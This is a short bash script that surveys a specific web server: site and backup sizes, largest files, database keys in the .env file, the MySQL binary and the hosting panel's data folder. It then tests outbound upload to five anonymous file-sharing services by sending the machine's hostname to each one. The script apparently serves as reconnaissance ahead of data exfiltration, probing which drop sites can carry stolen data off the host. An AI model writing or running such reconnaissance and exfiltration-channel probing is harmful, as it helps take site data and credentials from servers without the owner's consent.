#!/bin/bash
S=/www/wwwroot/www.yopinsd.com
echo '=== R1 total ==='
du -sh "$S"
echo '=== R2 top files ==='
ls -lh "$S" | awk '{print $5"|"$9}' | sort -h | tail -8
echo '=== R3 backup dir ==='
du -sh "$S/backup" 2>/dev/null
ls "$S/backup" 2>/dev/null | head -5
echo '=== R4 env db keys ==='
grep -E '^(DB_|DATABASE_)' "$S/.env" 2>/dev/null | grep -vi pass
echo '=== R5 mysql bin ==='
ls -l /www/server/mysql/bin/mysql 2>/dev/null
ls /www/server/panel/data/ 2>/dev/null | head -25
echo '=== R6 upload tests ==='
hostname > /tmp/t.txt
echo '-- tmpfiles'
curl -s -m 15 -F "file=@/tmp/t.txt" https://tmpfiles.org/api/v1/upload
echo ''
echo '-- temp.sh'
curl -s -m 15 --upload-file /tmp/t.txt https://temp.sh/up.txt
echo ''
echo '-- bashupload'
curl -s -m 15 bashupload.com -T /tmp/t.txt
echo ''
echo '-- litterbox'
curl -s -m 20 -F "reqtype=fileupload" -F "time=1h" -F "fileToUpload=@/tmp/t.txt" https://litterbox.catbox.moe/resources/internals/api.php
echo ''
echo '-- gofile'
GS=$(curl -s -m 10 https://api.gofile.io/servers)
echo "servers:$GS"
echo '=== R7 disk ==='
df -h /root | tail -1
echo REND
